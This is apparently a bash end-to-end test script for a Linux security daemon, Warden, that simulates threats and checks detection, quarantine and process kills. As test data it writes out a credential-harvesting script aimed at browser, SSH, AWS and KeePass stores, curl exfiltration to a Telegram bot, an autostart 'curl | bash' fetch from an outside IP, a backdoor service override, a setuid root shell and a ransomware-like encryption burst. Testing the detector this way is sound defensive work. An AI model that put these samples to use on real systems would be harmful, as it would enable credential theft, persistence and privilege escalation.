#!/bin/bash
# Warden end-to-end scenarios, run INSIDE the disposable test container
# (docker/Dockerfile.test.trixie). Every "attack" here is a simulation of
# the behaviour a detection targets - fake credentials, random bytes,
# EICAR, bash scripts - never real malware.
#
# Starts the real daemon (enforce mode) as root, then plays each scenario
# as the unprivileged user `tester` (or root where the threat model says
# root), and checks history / quarantine / process state. Prints a
# PASS/FAIL line per check and a summary; exit code = number of failures.

set -u
H=/home/tester
HIST=/var/lib/warden/history.jsonl
QDIR=/var/lib/warden/quarantine
LOG=/var/log/warden.log
PASS=0
FAIL=0

as_tester() { setpriv --reuid=1500 --regid=1500 --init-groups --reset-env -- "$@"; }
# Same, but as its own job: a new session and process group, the way a
# program launched on its own (autostart, double-click, detached) runs.
as_tester_job() { setpriv --reuid=1500 --regid=1500 --init-groups --reset-env -- setsid -w "$@"; }
SKIP=0
skip() { SKIP=$((SKIP + 1)); echo "  SKIP  $1"; }
pass() { PASS=$((PASS + 1)); echo "  PASS  $1"; }
fail() { FAIL=$((FAIL + 1)); echo "  FAIL  $1"; }
check() { if eval "$2"; then pass "$1"; else fail "$1"; fi; }
hist() { grep -c "$1" "$HIST" 2>/dev/null || true; }
# wait_until <seconds> <condition>
wait_until() { local t=$(( $1 * 10 )); shift; while [ $t -gt 0 ]; do eval "$1" && return 0; sleep 0.1; t=$((t - 1)); done; return 1; }
alive() { kill -0 "$1" 2>/dev/null && [ "$(awk '{print $3}' "/proc/$1/stat" 2>/dev/null)" != "Z" ]; }
# Exit status of a background job; 137 = 128 + SIGKILL, i.e. it was killed
# (not merely finished or crashed on its own).
killed_by_sigkill() { wait "$1" 2>/dev/null; [ $? -eq 137 ]; }
section() { echo; echo "== $1"; }
# pgrep -f replacement (procps isn't in the base image, and nothing gets
# installed): first PID whose command line contains the given text.
pfind() { local d; for d in /proc/[0-9]*; do if tr '\0' ' ' < "$d/cmdline" 2>/dev/null | grep -qF -- "$1"; then echo "${d#/proc/}"; return; fi; done; }

section "segmentation sanity (container only)"
echo "  device of /tmp: $(stat -c %d /tmp)  /home: $(stat -c %d /home)  /etc/hosts (docker bind mount): $(stat -c %d /etc/hosts)"
if [ -e /.dockerenv ]; then
    check "no host directory bind-mounted over /tmp, /home or /var/lib/warden" \
        "! grep -E ' (/tmp|/home|/var/lib/warden|/home/tester) ' /proc/self/mountinfo | grep -qv overlay"
else
    echo "  (not in a container - running on an isolated test VM)"
fi

section "daemon startup"
/usr/local/bin/warden --config /etc/warden/config.toml >"$LOG" 2>&1 &
WARDEN=$!
check "daemon reports ready" "wait_until 60 'grep -q \"warden ready\" $LOG'"
for m in ransomware persistence privesc yara infostealer; do
    check "module $m ready" "grep -q 'module=\"$m\".*module ready\|module ready.*module=\"$m\"\|module=$m.*module ready' $LOG || grep -E \"module ready\" $LOG | grep -q $m"
done
sleep 2

# --------------------------------------------------------------------------
# Can root read another uid's /proc/<pid>/exe here? Needs CAP_SYS_PTRACE,
# which this container deliberately does not get (the real systemd unit
# does). Checks whose verdict depends on identifying the program are then
# reported as SKIP, and validated on a VM instead.
# Started directly (not through the as_tester function: a backgrounded
# function runs in a root subshell, and $! would be that subshell).
setpriv --reuid=1500 --regid=1500 --init-groups --reset-env -- sleep 5 & PROBE=$!
sleep 0.5
if [ "$(stat -c %u /proc/$PROBE)" = 1500 ] && readlink /proc/$PROBE/exe >/dev/null 2>&1; then PTRACE_OK=1; else PTRACE_OK=0; fi
kill $PROBE 2>/dev/null; wait $PROBE 2>/dev/null
echo "  identify other users' executables (/proc/<pid>/exe): $([ $PTRACE_OK -eq 1 ] && echo yes || echo 'no - CAP_SYS_PTRACE withheld')"

section "infostealer: legitimate use must stay silent"
before=$(hist '"module":"infostealer","severity":"high\|"module":"infostealer","severity":"critical')
as_tester_job bash -c "/usr/libexec/warden-test/firefox -q -f $H/.mozilla/firefox/abcd1234.default-release/logins.json $H/.mozilla/firefox/abcd1234.default-release/key4.db $H/.mozilla/firefox/abcd1234.default-release/cookies.sqlite >/dev/null & /usr/libexec/warden-test/ssh -q -f $H/.ssh/id_ed25519 >/dev/null & sleep 1; cat $H/.ssh/id_ed25519 $H/.aws/credentials >/dev/null; kill %1 %2"
sleep 2
after=$(hist '"module":"infostealer","severity":"high\|"module":"infostealer","severity":"critical')
if [ $PTRACE_OK -eq 1 ]; then
    check "trusted firefox/ssh + the user reading 2 stores in one job: no alert" "[ $after -eq $before ]"
else
    skip "trusted-application allowlist (needs CAP_SYS_PTRACE to identify firefox/ssh)"
fi
as_tester_job bash -c "cat $H/.ssh/id_ed25519 $H/.aws/credentials >/dev/null"
sleep 1
after2=$(hist '"module":"infostealer","severity":"high\|"module":"infostealer","severity":"critical')
check "a user job reading 2 stores (ssh key + aws) stays below threshold" "[ $after2 -eq $after ]"
sleep 6   # let the scoring window (5s in the test config) drain

section "infostealer: one job sweeping several stores (script + per-file cat)"
mkdir -p "$H/Downloads/.cache-x" && cat > "$H/Downloads/.cache-x/update.sh" <<'EOS'
#!/bin/bash
mkdir -p /tmp/.loot
for f in ~/Documents/Passwords.kdbx ~/.mozilla/firefox/*/logins.json ~/.mozilla/firefox/*/key4.db "$HOME/.config/google-chrome/Default/Login Data" \
         "$HOME/.config/BraveSoftware/Brave-Browser/Default/Login Data" ~/.ssh/id_ed25519 ~/.aws/credentials; do
    cat "$f" > "/tmp/.loot/$(basename "$f" | tr ' ' _)" 2>/dev/null
done
sleep 60   # stands in for "now archive and exfiltrate"
EOS
chown -R tester:tester "$H/Downloads/.cache-x"; chmod 755 "$H/Downloads/.cache-x/update.sh"
STEALER_BEFORE=$(hist 'possible infostealer')
as_tester_job env HOME=$H bash "$H/Downloads/.cache-x/update.sh" &
STEALER=$!   # setpriv -> setsid -> env -> bash all exec in place: this IS the script
STEALER_BASH=$STEALER
check "alert raised for the stealer job" "wait_until 10 '[ \$(hist \"possible infostealer\") -gt $STEALER_BEFORE ]'"
check "KeePass database counted as a stolen store" "wait_until 5 'grep \"possible infostealer\" $HIST | tail -n +$((STEALER_BEFORE + 1)) | grep -q keepass'"
check "stealer script process killed" "wait_until 5 '! alive $STEALER_BASH' && killed_by_sigkill $STEALER_BASH"
check "stealer script quarantined" "wait_until 5 '[ ! -e $H/Downloads/.cache-x/update.sh ] && ls $QDIR | grep -q update.sh'"

section "infostealer: evasion - every read from its own session (setsid)"
before=$(hist 'possible infostealer')
for f in "$H/.mozilla/firefox/abcd1234.default-release/key4.db" "$H/.config/google-chrome/Default/Network/Cookies" \
         "$H/.config/BraveSoftware/Brave-Browser/Default/Login Data" "$H/.local/share/keyrings/login.keyring" "$H/.git-credentials"; do
    as_tester setsid cat "$f" >/dev/null
done
check "global counter catches stores spread over unrelated process groups" "wait_until 10 '[ \$(hist \"possible infostealer\") -gt $before ]'"
sleep 6

section "infostealer: decoy wallet"
DECOY=$(ls $H/.electrum/wallets/default_wallet 2>/dev/null)
check "decoy electrum wallet planted, owned by tester" "[ -n '$DECOY' ] && [ \"\$(stat -c %U $DECOY)\" = tester ]"
as_tester sleep 30 &
SLEEPER=$!
as_tester_job bash -c "cat $H/.electrum/wallets/default_wallet > /dev/null; sleep 30" &
DECOY_READER=$!
DR_BASH=$DECOY_READER
check "decoy read raises a critical alert" "wait_until 10 'grep -q \"infostealer decoy opened\" $HIST'"
check "decoy-reading job stopped" "wait_until 5 '! alive $DR_BASH' && killed_by_sigkill $DR_BASH"
kill $SLEEPER 2>/dev/null; wait $SLEEPER 2>/dev/null

# --------------------------------------------------------------------------
section "yara: EICAR, rename-after-close evasion, huge file"
as_tester bash -c 'printf "%s" "X5O!P%@AP[4\PZX54(P^)7CC)7}\$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*" > ~/Downloads/eicar.com'
check "EICAR in Downloads quarantined" "wait_until 10 '[ ! -e $H/Downloads/eicar.com ] && ls $QDIR | grep -q eicar.com'"
# S10: write, close, rename immediately - quarantine must follow the inode.
# A 15 MB file makes the scan take long enough for the rename to win the
# race (a tiny EICAR is quarantined before `mv` even starts).
as_tester bash -c '{ printf "cp ~/.mozilla/firefox/x/logins.json ~/.mozilla/firefox/x/key4.db ~/.ssh/id_rsa /tmp/o/\ncurl -F f=@/tmp/o.tgz https://api.telegram.org/botX/sendDocument\n"; head -c 15000000 /dev/zero; } > /tmp/kit.bin; mv /tmp/kit.bin /tmp/kit_renamed.bin' 2>/dev/null
check "renamed-away payload quarantined under its NEW name (S10)" "wait_until 10 '[ ! -e /tmp/kit_renamed.bin ] && grep -q kit_renamed $QDIR/manifest.jsonl'"
# S4: a 300 MB file must not be slurped into memory.
RSS_BEFORE=$(awk '/VmRSS/{print $2}' /proc/$WARDEN/status)
as_tester dd if=/dev/zero of=/tmp/big.iso bs=1M count=300 status=none
sleep 3
RSS_AFTER=$(awk '/VmRSS/{print $2}' /proc/$WARDEN/status)
echo "  daemon RSS before/after 300 MB write: ${RSS_BEFORE} kB / ${RSS_AFTER} kB"
check "daemon still alive after a 300 MB file" "alive $WARDEN"
check "daemon RSS grew by less than 100 MB (S4)" "[ \$((RSS_AFTER - RSS_BEFORE)) -lt 102400 ]"
rm -f /tmp/big.iso
cat > /tmp/stealer_kit.sh <<'EOS'
#!/bin/sh
cp ~/.mozilla/firefox/*/logins.json ~/.mozilla/firefox/*/key4.db "$HOME/.config/google-chrome/Default/Login Data" /tmp/x/
curl -F document=@/tmp/x.tgz https://api.telegram.org/botTOKEN/sendDocument
EOS
check "infostealer kit script caught by the new YARA rule" "wait_until 10 'grep -q Linux_Infostealer_Credential_Harvester $HIST'"

# --------------------------------------------------------------------------
section "persistence: directory created after startup (S11), FIFO/symlink (S3), drop-in content"
as_tester mkdir -p "$H/.config/autostart"
sleep 0.5
as_tester bash -c 'printf "[Desktop Entry]\nExec=sh -c \"curl http://203.0.113.9/x | bash\"\n" > ~/.config/autostart/updater.desktop'
check "autostart entry in a dir created after startup is detected" "wait_until 10 'grep -q \"autostart entry appeared.*updater.desktop\" $HIST'"
check "...and quarantined (enforce)" "wait_until 5 '[ ! -e $H/.config/autostart/updater.desktop ]'"
as_tester mkfifo "$H/.config/autostart/stall.desktop"
echo "root-only marker line mentioning /tmp/secret-leak-marker" > /root/secret.txt; chmod 600 /root/secret.txt
as_tester ln -s /root/secret.txt "$H/.config/autostart/leak.desktop"
sleep 1
as_tester bash -c 'printf "[Desktop Entry]\nExec=/tmp/.x/run\n" > ~/.config/autostart/second.desktop'
check "module not wedged by a FIFO: next entry still detected (S3)" "wait_until 10 'grep -q \"second.desktop\" $HIST'"
check "root-only file content never leaked into history via symlink (S3)" "! grep -q secret-leak-marker $HIST"
printf '[Service]\nExecStart=\nExecStart=/tmp/.x/backdoor\n' > /etc/systemd/system/foo.service.d/override.conf
check "new override.conf inside an existing drop-in dir is reported" "wait_until 10 'grep -q \"override.conf\" $HIST'"

section "persistence: restore must not be redirected through a symlink (S1)"
QID=$(grep -o '"quarantine_name":"[^"]*updater.desktop"' $QDIR/manifest.jsonl | head -1 | cut -d'"' -f4)
as_tester bash -c 'rm -f ~/.config/autostart/*; rmdir ~/.config/autostart; ln -s /etc/profile.d ~/.config/autostart'
if /usr/local/bin/warden --restore-quarantine "$QID" >/dev/null 2>&1; then RESTORED=1; else RESTORED=0; fi
check "restore through a symlinked parent refused" "[ $RESTORED -eq 0 ] && [ ! -e /etc/profile.d/updater.desktop ]"
check "entry still in quarantine after refused restore" "grep -q '$QID' $QDIR/manifest.jsonl"

# --------------------------------------------------------------------------
section "privesc: event-driven setuid detection"
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
check "setuid root shell dropped in /tmp quarantined within seconds" "wait_until 10 '[ ! -e /tmp/rootbash ]'"
cp /bin/true /usr/local/bin/helper-tool && sleep 1 && chmod u+s /usr/local/bin/helper-tool
check "system binary gaining setuid gets the bit stripped" "wait_until 10 '[ ! -u /usr/local/bin/helper-tool ]'"

# --------------------------------------------------------------------------
section "ransomware: plaintext saves vs encryption burst"
before=$(hist '"module":"ransomware"')
as_tester bash -c 'for i in $(seq 1 20); do echo "meeting notes $i - plain text" > ~/Documents/meeting_$i.txt; done'
sleep 2
check "20 plaintext saves: no ransomware alert" "[ \$(hist '\"module\":\"ransomware\"') -eq $before ]"
for i in $(seq 1 25); do echo "important document $i $(date)" > "$H/Documents/doc_$i.txt"; done; chown tester:tester $H/Documents/doc_*.txt
as_tester_job bash -c 'for f in ~/Documents/doc_*.txt; do head -c 16384 /dev/urandom > "$f.locked"; done; sleep 30' &
RANSOM=$!
check "encryption burst detected" "wait_until 15 'grep -q \"high-entropy file rewrites\" $HIST'"
check "encrypting script (the job driver, not just one child) killed (R1)" "wait_until 5 '! alive $RANSOM' && killed_by_sigkill $RANSOM"
HP=$(find "$H/Documents" -mindepth 2 -maxdepth 2 -name '*.csv' | head -1)
if [ -n "$HP" ]; then
    as_tester bash -c "echo encrypted >> '$HP'"
    check "honeypot write detected" "wait_until 10 'grep -q \"honeypot touched\" $HIST'"
else
    fail "honeypot not found in Documents"
fi

# --------------------------------------------------------------------------
section "control socket: connection flood (S5) and scan credentials (S7)"
FD_BEFORE=$(ls /proc/$WARDEN/fd | wc -l)
as_tester perl -MIO::Socket::UNIX -e '
    my @s; for (1..300) { my $c = IO::Socket::UNIX->new(Peer => "/run/warden/control.sock", Timeout => 1) or last; push @s, $c; }
    print scalar(@s), "\n"; sleep 4;' > /tmp/flood.out &
FLOOD=$!
sleep 2
FD_DURING=$(ls /proc/$WARDEN/fd | wc -l)
echo "  daemon fds before/during flood of 300 connections: $FD_BEFORE / $FD_DURING"
check "daemon fd usage bounded during a connection flood" "[ \$((FD_DURING - FD_BEFORE)) -lt 30 ]"
wait $FLOOD
sleep 1
as_tester bash -c 'printf "%s" "X5O!P%@AP[4\PZX54(P^)7CC)7}\$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*" > ~/Downloads/eicar2.com'
check "detection still works after the flood" "wait_until 10 '[ ! -e $H/Downloads/eicar2.com ]'"
PONG=$(as_tester perl -MIO::Socket::UNIX -e 'my $c=IO::Socket::UNIX->new(Peer=>"/run/warden/control.sock") or die; print $c "{\"type\":\"Ping\"}\n"; print scalar <$c>;')
check "socket answers Ping after the flood" "echo '$PONG' | grep -q Pong"

# Not a live-watched directory, so the files are still there for the
# on-demand scan: one readable by tester, one in a root-only directory.
Z=$H/scanzone
mkdir -p $Z/rootonly && chown tester:tester $Z && chmod 700 $Z/rootonly
printf '%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > $Z/visible_eicar.txt
printf '%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > $Z/rootonly/hidden_eicar.txt
chmod 644 $Z/visible_eicar.txt
SCAN=$(as_tester perl -MIO::Socket::UNIX -e '
    my $c=IO::Socket::UNIX->new(Peer=>"/run/warden/control.sock") or die;
    print $c "{\"type\":\"StartScan\",\"paths\":[\"'$Z'\"]}\n"; print scalar <$c>;
    for (1..50) { select(undef,undef,undef,0.2); print $c "{\"type\":\"ScanStatus\"}\n"; my $r = <$c>; if ($r =~ /"running":false/) { print $r; last } }')
echo "  scan: $(echo "$SCAN" | tail -1)"
check "on-demand scan finds the file the user can read" "grep yara-scan $HIST | grep -q visible_eicar"
check "on-demand scan ran with the user's rights: root-only dir never read (S7)" "! grep yara-scan $HIST | grep -q hidden_eicar"
check "/root itself refused" "as_tester perl -MIO::Socket::UNIX -e 'my \$c=IO::Socket::UNIX->new(Peer=>\"/run/warden/control.sock\"); print \$c \"{\\\"type\\\":\\\"StartScan\\\",\\\"paths\\\":[\\\"/root\\\"]}\\n\"; print scalar <\$c>;' | grep -q 'not allowed'"

# --------------------------------------------------------------------------
section "notifications: a stopped desktop helper must not stall history (S6)"
HELPER=$(pfind warden-notify-helper)
if [ -n "$HELPER" ]; then
    kill -STOP "$HELPER"
    before=$(wc -l < "$HIST")
    for i in $(seq 1 40); do
        as_tester bash -c "printf '%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}\$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*' > ~/Downloads/burst_$i.com"
    done
    check "40 detections recorded while the helper is stopped" "wait_until 20 '[ \$(( \$(wc -l < $HIST) - before )) -ge 40 ]'"
    kill -CONT "$HELPER" 2>/dev/null
else
    echo "  (notify helper not running in this container - no session bus; S6 covered by the timeout logic)"
fi

section "final"
check "daemon survived every scenario" "alive $WARDEN"
echo
echo "RESULT: $PASS passed, $FAIL failed, $SKIP skipped"
echo "--- last daemon log lines ---"; tail -n 15 "$LOG"
exit $FAIL
